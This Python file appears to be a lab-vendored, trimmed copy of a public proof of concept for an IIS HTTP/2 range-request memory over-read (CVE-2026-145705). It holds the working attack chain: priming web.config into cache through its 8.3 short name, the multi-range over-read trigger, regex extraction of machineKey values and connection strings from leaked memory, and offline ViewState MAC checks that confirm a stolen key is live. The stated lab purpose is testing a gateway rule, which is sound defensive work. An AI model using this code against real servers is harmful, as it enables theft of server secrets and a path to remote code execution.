#!/usr/bin/env python3
"""The upstream CVE-2026-145705 (iis2bleed) proof of concept, vendored and trimmed.

Upstream: https://github.com/caveeroo/IIS2BLEED , file `iis2bleed.py` (1,534 lines), cloned on
2026-12-10 and kept here as `lab/iis-145705/reference_poc.py`. Every function below is
byte-identical to upstream; only the module header differs, and what it drops is named here.

Kept - the parts that decide whether a response is the bug, and nothing else:
  `parse_multipart`, `find_stale_part`, `scan_secrets`, `assess_machine_keys`,
  `verify_viewstate_mac` (with `MAC_ALGS`, `mac_key_modifiers`, `sp800_108_derive`,
  `viewstate_purpose_contexts`, `_binary_writer_string`), `decode_chunked_body`,
  `decode_h1_body`, `fetch_page`, `mk_h1_socket`, `format_authority`, `short_8dot3`,
  `file_request_candidates`, `default_markers`, `extract_file_regions`, `prepare_vehicle`,
  `pull_config_behind`, `over_read`, `diag_line`, `log`, `H2Error`, `StreamReset`, and the
  constants those read (`UA`, `SHORT_NAMES`, `N_SWEEP`, `MIN_VEHICLE`, `MAX_VEHICLE`,
  `WELL_KNOWN_VEHICLES`, `SECRETS`).

Dropped - `H2Client`/`ResponseState`, the argparse CLI, the per-target report writers, and the
`h2` import, which upstream guards with `sys.exit("[!] 'h2' missing ...")`. The reason is one
sentence upstream: the bug exists only where HTTP/2 (or HTTP/3) is served, so upstream's client is
an h2 client, and the lab has no HTTP/2 peer to point it at (lab/apps/iis.md). `poc.py` in this
directory supplies `H1Client`, a stdlib HTTP/1.1 client with the same
`request(path, extra_headers=None, method="GET")` signature `H2Client.request` has, so the
*validation* logic stays upstream's and only the transport is substituted. That substitution is
the entry's documented limit, recorded in lab/exploits/CVE-2026-145705/manifest.json: on HTTP/1.1
a real http.sys does not reach the vulnerable code path, so the direct pair proves the response
shape and the secret recovery, and HTTP/2 is proven where the lab does speak it - the gateway
listener, which serves h2c and is the component whose rule is under test.
"""

import base64
import binascii
import hashlib
import hmac
import re
import socket
import ssl
import struct


UA = "iis2bleed-audit/2.0"

# 8.3 short name of web.config (default on the system volume; write-up: IIS
# caches the file BEFORE rejecting the short name).
SHORT_NAMES = ["WEB~1.CON"]

# Write-up "Placing web.config beside a public file": over-reads from 256 B to
# 12,288 B reached the key ~12 KB into the 57,180-byte config on DNN 10.4.1.
N_SWEEP = [256, 512, 1024, 2048, 3072, 4096, 6144, 8192,
           10240, 12288, 16384, 24576, 32768, 65536, 131072]

# Write-up: "the exploit refuses files under 4 KB to avoid this small-buffer
# path" (bugcheck 0x3B) and "files up to 256 KB" (IIS file cache limit).
MIN_VEHICLE = 4096
MAX_VEHICLE = 256 * 1024

WELL_KNOWN_VEHICLES = [
    "/_IISSTART.png",            # IIS default image (first choice)
    "/iisstart.png",             # standard name of the IIS welcome image
    "/assets/logo.png", "/images/logo.png", "/img/logo.png", "/logo.png",
    "/favicon.ico", "/css/site.css", "/js/site.js", "/Content/logo.png",
]

# Patterns are evaluated only against one validated out-of-bounds tail.
SECRETS = [
    ("machineKeyElement", re.compile(rb"<machineKey[^>]{0,512}>", re.IGNORECASE | re.DOTALL)),
    ("validationKey",    re.compile(rb'validationKey\s*=\s*"([0-9a-fA-F]{40,300})"', re.IGNORECASE)),
    ("decryptionKey",    re.compile(rb'decryptionKey\s*=\s*"([0-9a-fA-F]{16,300})"', re.IGNORECASE)),
    ("connectionString", re.compile(rb'connectionString\s*=\s*"([^"]{4,2048})"', re.IGNORECASE)),
    ("web.config",       re.compile(rb"<configuration[^\n]{0,120}>", re.IGNORECASE)),
    ("configSource",     re.compile(rb'configSource\s*=\s*"([^"]{1,200})"', re.IGNORECASE)),
]


def format_authority(host, port, tls):
    shown_host = f"[{host}]" if ":" in host else host
    default_port = 443 if tls else 80
    return shown_host if port == default_port else f"{shown_host}:{port}"


def mk_h1_socket(host, port, tls, timeout=10.0, insecure=False):
    """Plain socket (no ALPN) for the HTTP/1.1 counter-probe."""
    raw = socket.create_connection((host, port), timeout=timeout)
    raw.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    if tls:
        ctx = ssl.create_default_context()
        if insecure:
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
        return ctx.wrap_socket(raw, server_hostname=host)
    return raw


class H2Error(Exception):
    pass


class StreamReset(H2Error):
    """RST_STREAM — write-up: uncommitted page -> exception -> RST_STREAM.
    The connection usually stays usable; no sweep abort."""


def parse_multipart(body, content_type):
    """Split multipart/byteranges into parts (per the write-up sketch: part
    headers with Content-Range live IN the body, not in the HTTP headers)."""
    m = re.search(
        r'(?:^|;)\s*boundary\s*=\s*(?:"([^"]+)"|([^;,\s]+))',
        content_type or "", re.IGNORECASE)
    if not m:
        return None
    boundary = m.group(1) or m.group(2)
    delim = b"--" + boundary.encode()
    parts = []
    for raw_seg in body.split(delim):
        seg = raw_seg
        if seg.startswith(b"\r\n"):
            seg = seg[2:]
        if not seg or not seg.strip(b"\r\n"):
            continue
        # RFC multipart closing delimiter, optionally followed by transport
        # padding and an epilogue CRLF. IIS emits "--\r\n\r\n" here.
        if seg.startswith(b"--") and not seg[2:].strip(b" \t\r\n"):
            continue
        if seg.endswith(b"\r\n"):
            seg = seg[:-2]
        head, sep, data = seg.partition(b"\r\n\r\n")
        if not sep:
            return None
        crm = re.search(rb"Content-Range:\s*bytes\s+(\d+)-(\d+)/(\d+)", head, re.IGNORECASE)
        parts.append({
            "range": tuple(int(x) for x in crm.groups()) if crm else None,
            "data": data,
        })
    return parts


def sha256_hex(data):
    return hashlib.sha256(data).hexdigest()


def find_stale_part(parts, requested_start, vehicle_body, response_body):
    """Require the exact request-bound two-part stale-count response."""
    size = len(vehicle_body)
    evidence = {
        "requested_start": requested_start,
        "vehicle_total": size,
        "vehicle_sha256": sha256_hex(vehicle_body),
        "response_body_length": len(response_body),
        "response_sha256": sha256_hex(response_body),
        "wrapped_range_seen": any(
            p.get("range") and p["range"][1] < p["range"][0]
            for p in (parts or [])),
    }
    if not parts or len(parts) != 2:
        return None, None, "expected exactly two multipart parts", evidence

    public = vehicle_body[requested_start:]
    public_hash = sha256_hex(public)
    normal, stale = parts
    evidence.update({
        "expected_public_length": len(public),
        "expected_public_sha256": public_hash,
        "part1_length": len(normal["data"]),
        "part1_sha256": sha256_hex(normal["data"]),
    })
    expected_normal = (requested_start, size - 1, size)
    if normal.get("range") != expected_normal:
        return None, None, "part 1 range is not request-bound", evidence
    if len(normal["data"]) != len(public) or \
            sha256_hex(normal["data"]) != public_hash:
        return None, None, "part 1 does not match vehicle[N:]", evidence

    expected_stale = (requested_start,
                      (requested_start - 2) % (2 ** 64), size)
    evidence.update({
        "stale_part_index": 1,
        "stale_range": stale.get("range"),
        "stale_part_length": len(stale["data"]),
    })
    if stale.get("range") != expected_stale:
        return None, None, "part 2 is not the exact wrapped request range", evidence
    if len(stale["data"]) != size:
        return None, None, "wrapped part length does not equal vehicle size", evidence
    public_prefix = stale["data"][:len(public)]
    evidence["stale_public_prefix_sha256"] = sha256_hex(public_prefix)
    if sha256_hex(public_prefix) != public_hash:
        return None, None, "wrapped part prefix does not match vehicle[N:]", evidence
    return 1, stale, None, evidence


def scan_secrets(blob):
    hits = []
    for name, rx in SECRETS:
        for match in rx.finditer(blob):
            value = (match.group(0)
                     if name in ("machineKeyElement", "web.config")
                     else match.group(1))
            hits.append({
                "name": name,
                "value": value,
                "offset": match.start(),
                "end": match.end(),
            })
    return hits


# --------------------------------------------------------------------------
# Step 5: live validation of a leaked machineKey against the application
#
# Legacy compatibility modes sign data with the master validation key and a
# page modifier derived from __VIEWSTATEGENERATOR. Framework45 derives a
# purpose-specific signing key with SP800-108 and does not use the generator.
# Both paths are checked offline against the page's own signed __VIEWSTATE; a
# byte-exact MAC match proves that the leaked validation key is live for that
# application path.


MAC_ALGS = {
    "SHA1": (hashlib.sha1, 20),
    "HMACSHA256": (hashlib.sha256, 32),
    "HMACSHA384": (hashlib.sha384, 48),
    "HMACSHA512": (hashlib.sha512, 64),
    "MD5": (hashlib.md5, 16),
}

_VIEWSTATE_RE = re.compile(
    r'id="__VIEWSTATE"\s+value="([^"]*)"', re.IGNORECASE)
_GENERATOR_RE = re.compile(
    r'id="__VIEWSTATEGENERATOR"\s+value="([0-9A-Fa-f]{1,8})"', re.IGNORECASE)


def mac_key_modifiers(generator_hex):
    value = int(generator_hex, 16)
    signed = value - (1 << 32) if value >= (1 << 31) else value
    return [
        ("generator-le32", struct.pack("<I", value)),
        ("generator-be32", struct.pack(">I", value)),
        ("decimal-utf16", str(value).encode("utf-16-le")),
        ("signed-decimal-utf16", str(signed).encode("utf-16-le")),
        ("empty", b""),
    ]


# Framework45 (machineKey compatibilityMode >= Framework45, the default once
# httpRuntime targetFramework is 4.5+). ASP.NET stops signing the ViewState
# with the master key directly: it derives a per-purpose key with the SP800-108
# counter-mode KDF and then encrypt-then-MACs, so the ViewState is opaque and
# the MAC covers the ciphertext. Verification only needs the MAC, not the


VIEWSTATE_PURPOSE = b"WebForms.HiddenFieldPageStatePersister.ClientState"


def _binary_writer_string(text):
    """BinaryWriter.Write(string): 7-bit encoded length prefix, then UTF-8."""
    encoded = text.encode("utf-8")
    out = bytearray()
    length = len(encoded)
    while length >= 0x80:
        out.append((length & 0x7F) | 0x80)
        length >>= 7
    out.append(length)
    return bytes(out) + encoded


def sp800_108_derive(master_key, label, context, length, prf=hashlib.sha512):
    """NIST SP800-108 counter mode, as System.Web.Security.Cryptography uses."""
    out = b""
    counter = 1
    total_bits = struct.pack(">I", length * 8)
    while len(out) < length:
        block = (struct.pack(">I", counter) + label + b"\x00"
                 + context + total_bits)
        out += hmac.new(master_key, block, prf).digest()
        counter += 1
    return out[:length]


def viewstate_purpose_contexts(page_path):
    """Specific purposes for a page: its directory and its generated type name.

    /app/dir/page.aspx -> "TemplateSourceDirectory: /APP/DIR", "Type: PAGE_ASPX"
    ASP.NET upper-cases both; the as-is spelling is kept as a fallback.
    """
    path = page_path.split("?", 1)[0]
    directory, _, leaf = path.rpartition("/")
    directory = directory or "/"
    type_name = leaf.replace(".", "_")
    contexts = []
    for transform in (str.upper, lambda value: value):
        contexts.append((
            f"{transform(directory)}|{transform(type_name)}",
            _binary_writer_string(
                "TemplateSourceDirectory: " + transform(directory))
            + _binary_writer_string("Type: " + transform(type_name)),
        ))
    contexts.append(("none", b""))
    return contexts


def verify_viewstate_mac(viewstate_b64, validation_key_hex, generator_hex,
                         page_path):
    """Return the matching scheme, or None if the key does not sign this page.

    Tries the legacy construction (Framework20SP1/SP2: the master key signs the
    plaintext, keyed by the page's client-state identifier) and then the
    Framework45 construction (a purpose-derived key signs the ciphertext).
    """
    try:
        raw = base64.b64decode(viewstate_b64, validate=True)
        master = bytes.fromhex(validation_key_hex)
    except (ValueError, binascii.Error):
        return None

    if generator_hex:
        modifiers = mac_key_modifiers(generator_hex)
        for alg, (ctor, mac_len) in MAC_ALGS.items():
            if len(raw) <= mac_len:
                continue
            data, observed = raw[:-mac_len], raw[-mac_len:]
            for label, modifier in modifiers:
                if hmac.compare_digest(
                        hmac.new(master, data + modifier, ctor).digest(),
                        observed):
                    return {
                        "compatibility_mode": "Framework20SP1/SP2",
                        "validation_algorithm": alg,
                        "mac_key_modifier": label,
                        "viewstate_bytes": len(raw),
                        "viewstate_encrypted": False,
                        "mac_hex": observed.hex(),
                    }

    key_lengths = [len(master)]
    key_lengths += [n for n in (32, 64) if n != len(master)]
    derived_keys = []
    for context_name, context in viewstate_purpose_contexts(page_path):
        for key_length in key_lengths:
            for prf in (hashlib.sha512, hashlib.sha256):
                derived_keys.append((
                    context_name,
                    key_length,
                    f"SP800-108-CTR/HMAC{prf().name.upper()}",
                    sp800_108_derive(
                        master, VIEWSTATE_PURPOSE, context, key_length, prf),
                ))

    for alg, (ctor, mac_len) in MAC_ALGS.items():
        if len(raw) <= mac_len:
            continue
        data, observed = raw[:-mac_len], raw[-mac_len:]
        for context_name, key_length, kdf, derived in derived_keys:
            if hmac.compare_digest(
                    hmac.new(derived, data, ctor).digest(), observed):
                return {
                    "compatibility_mode": "Framework45",
                    "validation_algorithm": alg,
                    "kdf": kdf,
                    "derived_key_bytes": key_length,
                    "purpose_context": context_name,
                    "viewstate_bytes": len(raw),
                    "viewstate_encrypted": True,
                    "mac_hex": observed.hex(),
                }
    return None


def decode_chunked_body(wire_body, max_body):
    """Decode an RFC 9112 chunked body, including extensions and trailers."""
    decoded = bytearray()
    position = 0
    while True:
        line_end = wire_body.find(b"\r\n", position)
        if line_end < 0:
            return None
        size_text = wire_body[position:line_end].split(b";", 1)[0].strip()
        if not size_text or not re.fullmatch(rb"[0-9A-Fa-f]+", size_text):
            return None
        size = int(size_text, 16)
        position = line_end + 2
        if size == 0:
            if wire_body[position:position + 2] == b"\r\n":
                return bytes(decoded)
            trailer_end = wire_body.find(b"\r\n\r\n", position)
            return bytes(decoded) if trailer_end >= 0 else None
        if len(decoded) + size > max_body:
            return None
        chunk_end = position + size
        if (chunk_end + 2 > len(wire_body)
                or wire_body[chunk_end:chunk_end + 2] != b"\r\n"):
            return None
        decoded.extend(wire_body[position:chunk_end])
        position = chunk_end + 2


def decode_h1_body(response, max_body):
    """Extract and frame-decode one complete HTTP/1.1 response body."""
    head, separator, body = response.partition(b"\r\n\r\n")
    if not separator or len(head) > 64 * 1024:
        return None
    headers = {}
    for line in head.split(b"\r\n")[1:]:
        name, colon, value = line.partition(b":")
        if colon:
            headers[name.strip().lower()] = value.strip()

    transfer_encoding = headers.get(b"transfer-encoding", b"")
    codings = [coding.strip().lower()
               for coding in transfer_encoding.split(b",") if coding.strip()]
    if codings:
        if codings[-1].split(b";", 1)[0] != b"chunked":
            return None
        return decode_chunked_body(body, max_body)

    content_length = headers.get(b"content-length")
    if content_length is not None:
        try:
            length = int(content_length)
        except ValueError:
            return None
        if length < 0 or length > max_body or len(body) < length:
            return None
        return body[:length]
    return body if len(body) <= max_body else None


def fetch_page(host, port, tls, path, timeout=10.0, insecure=False,
               max_body=1024 * 1024):
    """Single read-only GET over HTTP/1.1. Returns the body, or None."""
    sock = None
    try:
        sock = mk_h1_socket(host, port, tls, timeout=timeout, insecure=insecure)
        sock.sendall((f"GET {path} HTTP/1.1\r\n"
                      f"Host: {format_authority(host, port, tls)}\r\n"
                      f"User-Agent: {UA}\r\nAccept-Encoding: identity\r\n"
                      f"Connection: close\r\n\r\n").encode())
        buf = bytearray()
        wire_limit = max_body * 2 + 64 * 1024
        while True:
            chunk = sock.recv(16384)
            if not chunk:
                break
            if len(buf) + len(chunk) > wire_limit:
                return None
            buf.extend(chunk)
    except (OSError, ssl.SSLError):
        return None
    finally:
        if sock is not None:
            try:
                sock.close()
            except OSError:
                pass
    body = decode_h1_body(bytes(buf), max_body)
    if body is None:
        return None
    return body.decode("utf-8", "replace")


_MACHINE_KEY_TAG_RE = re.compile(rb"<machineKey\b[^>]{0,2048}>", re.IGNORECASE | re.DOTALL)


def assess_machine_keys(blob):
    assessments = []
    for match in _MACHINE_KEY_TAG_RE.finditer(blob):
        tag = match.group(0)
        validation = re.search(
            rb'\bvalidationKey\s*=\s*"([^"]+)"', tag, re.IGNORECASE)
        decryption = re.search(
            rb'\bdecryptionKey\s*=\s*"([^"]+)"', tag, re.IGNORECASE)
        validation_value = validation.group(1) if validation else b""
        decryption_value = decryption.group(1) if decryption else b""
        explicit_validation = bool(re.fullmatch(
            rb"[0-9a-fA-F]{40,128}", validation_value))
        explicit_decryption = bool(re.fullmatch(
            rb"(?:[0-9a-fA-F]{16}|[0-9a-fA-F]{32}|"
            rb"[0-9a-fA-F]{48}|[0-9a-fA-F]{64})",
            decryption_value))
        assessments.append({
            "offset": match.start(),
            "element_seen": True,
            "explicit_validation_key_candidate": explicit_validation,
            "explicit_decryption_key_candidate": explicit_decryption,
            "explicit_key_pair_candidate":
                explicit_validation and explicit_decryption,
            "application_path_validated": False,
            "key_validation_succeeded": False,
            "rce_ready": False,
        })
    return assessments


# --------------------------------------------------------------------------
# Target file: 8.3 short names, request candidates, marker extraction
# --------------------------------------------------------------------------

_INVALID_83 = re.compile(r"[^A-Za-z0-9_!#$%&(){}@^`~']")


def short_8dot3(basename, index=1):
    """Approximate the 8.3 short name per NTFS rules (write-up: web.config ->
    WEB~1.CON). Base >8 chars -> first 6 + ~n; extension >3 -> first 3; if the
    name is already 8.3-conformant it stays as is. Try index ~1 first, ~2 for
    collisions."""
    base, _, ext = basename.partition(".")
    base = _INVALID_83.sub("", base).upper()
    ext = ext.upper()
    if 1 <= len(base) <= 8 and 0 < len(ext) <= 3:
        return f"{base}.{ext}" if ext else base
    b = base[:6] if len(base) > 8 else base
    e = ext[:3]
    return f"{b}~{index}.{e}" if e else f"{b}~{index}"


def file_request_candidates(path):
    """Request paths for a target file: 8.3 short names (~1, ~2) in the file's
    directory + the real name (write-up: '.bak readable by their real name:
    IIS caches the file before it answers 404'; protected files are cached
    before authorization)."""
    path = "/" + path.lstrip("/")
    dirp, _, basename = path.rpartition("/")
    dirp = dirp if dirp else ""
    cands = []
    for idx in (1, 2):
        cands.append(f"{dirp}/{short_8dot3(basename, idx)}".replace("//", "/"))
    cands.append(path)
    seen, out = set(), []
    for c in cands:
        if c not in seen:
            seen.add(c)
            out.append(c)
    return out


def default_markers(path):
    """Expected text markers per file type (write-up 'What leaks' /
    'Other files'): split configs contain section elements, .aspx source code
    contains <% ... %>."""
    ext = path.rsplit(".", 1)[-1].lower() if "." in path else ""
    if ext in ("config", "xml"):
        return [b"<configuration", b"<machineKey", b"<connectionStrings",
                b"<appSettings", b"<system.web", b"<?xml"]
    if ext == "aspx":
        return [b"<%", b"<!DOCTYPE", b"<html"]
    if ext in ("bak", "old", "txt", "ini", "log", "json"):
        return []  # everything is a candidate — narrow down via --expect
    return []


def extract_file_regions(blob, marker, max_regions=8):
    """Find 'marker' in the leak and cut out the surrounding printable region
    (heuristic: file content = printable bytes + whitespace/UTF-8, heap binary
    data = runs of non-printables longer than 8 bytes)."""
    regions = []
    for m in re.finditer(re.escape(marker), blob):
        start = m.start()
        i, gap, lo = start, 0, start
        while i > 0 and gap < 8:
            b = blob[i - 1]
            if (9 <= b <= 13) or (32 <= b < 127) or b >= 160:
                gap = 0
                lo = i - 1
            else:
                gap += 1
            i -= 1
        j, gap, hi = m.end(), 0, m.end()
        while j < len(blob) and gap < 8:
            b = blob[j]
            if (9 <= b <= 13) or (32 <= b < 127) or b >= 160:
                gap = 0
                hi = j + 1
            else:
                gap += 1
            j += 1
        regions.append(blob[lo:hi])
        if len(regions) >= max_regions:
            break
    return regions


# --------------------------------------------------------------------------
# Attack chain


def log(msg):
    print(msg, flush=True)


def prepare_vehicle(cli, path):
    """Qualify and cache the vehicle in the same ordered two-hit sequence."""
    snapshots, statuses = [], []
    for hit in (1, 2):
        st, hdr, body = cli.request(path)
        statuses.append(st)
        if st != 200:
            return None, None, f"hit {hit}: HTTP {st}", hdr, statuses
        encoding = hdr.get("content-encoding", "identity").lower()
        if encoding != "identity":
            return (None, None, f"hit {hit}: content-encoding {encoding}",
                    hdr, statuses)
        size = len(body)
        if not (MIN_VEHICLE <= size <= MAX_VEHICLE):
            return (None, None,
                    (f"hit {hit}: size {size} outside "
                     f"[{MIN_VEHICLE}, {MAX_VEHICLE}]"), hdr, statuses)
        cl = hdr.get("content-length")
        try:
            if cl and int(cl) != size:
                return (None, None,
                        f"hit {hit}: Content-Length {cl} != body {size}",
                        hdr, statuses)
        except ValueError:
            return (None, None, f"hit {hit}: invalid Content-Length {cl!r}",
                    hdr, statuses)
        snapshots.append((body, hdr))
    if sha256_hex(snapshots[0][0]) != sha256_hex(snapshots[1][0]):
        return (None, None, "vehicle changed between the two cache hits",
                snapshots[1][1], statuses)
    body, hdr = snapshots[1]
    return len(body), body, None, hdr, statuses


def pull_config_behind(cli, short_name):
    """Step 2: have web.config cached via the 8.3 short name (2x 404)."""
    statuses = []
    for _ in range(2):
        try:
            st, _hdr, _body = cli.request(f"/{short_name}")
            statuses.append(st)
        except StreamReset as e:
            statuses.append(str(e))
    return statuses


def over_read(cli, vehicle, vehicle_body, n):
    """Steps 3+4: HTTP/2 multi-range trigger.
    Range 1 starts at EOF (unsatisfiable -> stale slot), range 2 = bytes=N-.
    Returns the response and exact request/vehicle binding evidence."""
    size = len(vehicle_body)
    rng = f"bytes={size}-,{n}-"
    st, hdr, body = cli.request(vehicle, [("range", rng)])
    if st != 206:
        return (st, None, None, None,
                {"response_body_length": len(body),
                 "response_sha256": sha256_hex(body)},
                "trigger did not return HTTP 206")
    parts = parse_multipart(body, hdr.get("content-type"))
    idx, stale, reason, evidence = find_stale_part(
        parts, n, vehicle_body, body)
    return st, parts, idx, stale, evidence, reason


# Headers indicating a proxy/CDN or specific behavior (write-up: "Does a CDN or
# reverse proxy protect my server? Only if it stops the request from reaching


PROXY_HINT_HEADERS = ("via", "x-cache", "x-served-by", "x-proxy", "cf-ray",
                      "x-cdn", "x-varnish", "x-drupal-cache", "age")
DIAG_HEADERS = PROXY_HINT_HEADERS + ("server", "x-powered-by", "alt-svc",
                                     "accept-ranges", "etag", "last-modified",
                                     "x-aspnet-version")


def diag_line(hdr):
    interesting = {k: hdr[k] for k in DIAG_HEADERS if k in hdr}
    hints = [k for k in PROXY_HINT_HEADERS if k in hdr]
    return interesting, hints
